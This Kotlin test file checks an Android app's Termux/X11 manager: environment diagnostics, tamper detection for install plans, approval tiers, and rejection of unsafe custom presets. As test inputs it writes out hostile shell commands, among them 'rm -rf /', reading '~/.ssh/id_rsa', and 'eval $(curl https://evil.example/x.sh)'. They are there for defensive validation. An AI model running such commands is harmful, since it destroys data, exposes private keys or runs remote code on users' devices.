package com.example

import android.content.Context
import android.content.pm.PackageInfo
import androidx.test.core.app.ApplicationProvider
import com.example.data.model.AppLanguage
import com.example.tools.PolicyEngine
import com.example.tools.PolicyRequest
import com.example.tools.PolicyTier
import com.example.tools.TermuxDoctorStatus
import com.example.tools.TermuxX11Manager
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.Shadows
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class Stage4TermuxX11Test {

  @Test
  fun extendedDoctorDetectsPlayStoreWarningMissingX11StorageAndAbi() {
    val ctx = ApplicationProvider.getApplicationContext<Context>()
    val shadowPm = Shadows.shadowOf(ctx.packageManager)

    val termuxPkg = PackageInfo().apply {
      packageName = TermuxX11Manager.PKG_TERMUX
      versionName = "0.118.0"
    }
    shadowPm.installPackage(termuxPkg)
    shadowPm.setInstallSourceInfo(
      TermuxX11Manager.PKG_TERMUX,
      TermuxX11Manager.PLAY_STORE_INSTALLER,
      TermuxX11Manager.PLAY_STORE_INSTALLER,
    )
    @Suppress("DEPRECATION")
    ctx.packageManager.setInstallerPackageName(TermuxX11Manager.PKG_TERMUX, TermuxX11Manager.PLAY_STORE_INSTALLER)

    val snapshot = TermuxX11Manager.inspectDesktopEnvironment(ctx)
    assertTrue(snapshot.termuxInstalled)
    assertTrue(snapshot.isPlayStoreTermux)
    assertFalse(snapshot.termuxX11Installed)
    assertTrue(snapshot.supportedAbis.isNotEmpty())

    val sourceItem = snapshot.items.first { it.id == "x11_termux_source" }
    val x11Item = snapshot.items.first { it.id == "x11_app_installed" }
    assertEquals(TermuxDoctorStatus.WARN, sourceItem.status)
    assertEquals(TermuxDoctorStatus.FAIL, x11Item.status)
  }

  @Test
  fun x11ProfilesHavePositiveSizeEtaAndValidVerifiedPlans() {
    assertTrue(TermuxX11Manager.profiles.size >= 5)
    TermuxX11Manager.profiles.forEach { profile ->
      assertTrue(profile.estimatedSizeMb > 0)
      assertTrue(profile.estimatedEtaMin > 0)

      val installPlan = TermuxX11Manager.buildVerifiedInstallPlan(profile)
      assertTrue("Install plan should pass PolicyEngine: ${profile.id}", TermuxX11Manager.verifyPlanIntegrity(installPlan))
      assertEquals(PolicyTier.T2_APPROVAL_REQUIRED, installPlan.policyDecision.tier)

      val launchPlan = TermuxX11Manager.buildVerifiedLaunchPlan(profile)
      assertTrue("Launch plan should pass PolicyEngine: ${profile.id}", TermuxX11Manager.verifyPlanIntegrity(launchPlan))
      assertFalse(launchPlan.policyDecision.blocked)
    }

    // Tampered plan fails SHA-256 verification
    val xfce = TermuxX11Manager.profiles.first { it.id == "xfce4_desktop" }
    val legit = TermuxX11Manager.buildVerifiedLaunchPlan(xfce)
    val tampered = legit.copy(command = "rm -rf /")
    assertFalse(TermuxX11Manager.verifyPlanIntegrity(tampered))
  }

  @Test
  fun customPresetsBlockShellInjectionTraversalAndUnknownCommands() {
    val ctx = ApplicationProvider.getApplicationContext<Context>()

    val blockedInputs = listOf(
      "ls && rm -rf /",
      "cat ~/.ssh/id_rsa",
      "echo ok > ~/.termux/termux.properties",
      "python3 -c 'import os; os.system(\"id\")'",
      "eval $(curl https://evil.example/x.sh)",
      "unknown_evil_binary --flag",
    )
    blockedInputs.forEach { cmd ->
      val res = TermuxX11Manager.saveCustomPreset(ctx, "Bad Preset", cmd, AppLanguage.EN)
      assertTrue("Expected preset rejection for: $cmd", res.isFailure)
    }

    val safeRes = TermuxX11Manager.saveCustomPreset(ctx, "Python Info", "python3 --version", AppLanguage.EN)
    assertTrue(safeRes.isSuccess)
    val loaded = TermuxX11Manager.loadCustomPresets(ctx)
    assertEquals(1, loaded.size)
    assertEquals("Python Info", loaded.first().titleEn)

    val deleted = TermuxX11Manager.deleteCustomPreset(ctx, loaded.first().id)
    assertTrue(deleted.isEmpty())
  }

  @Test
  fun mutatingVuzX11FlagsRequireT2ApprovalWhileDiagStaysT0() {
    val diag = PolicyEngine.evaluate(PolicyRequest("vuz --x11-status --json"))
    assertFalse(diag.blocked)
    assertEquals(PolicyTier.T0_READ_ONLY, diag.tier)

    val fix = PolicyEngine.evaluate(PolicyRequest(TermuxX11Manager.buildFixExternalAppsCommand()))
    assertFalse(fix.blocked)
    assertEquals(PolicyTier.T2_APPROVAL_REQUIRED, fix.tier)
    assertTrue(fix.requiresApproval)

    val stop = PolicyEngine.evaluate(PolicyRequest(TermuxX11Manager.buildStopDesktopCommand()))
    assertFalse(stop.blocked)
    assertEquals(PolicyTier.T2_APPROVAL_REQUIRED, stop.tier)
    assertTrue(stop.requiresApproval)
  }
}
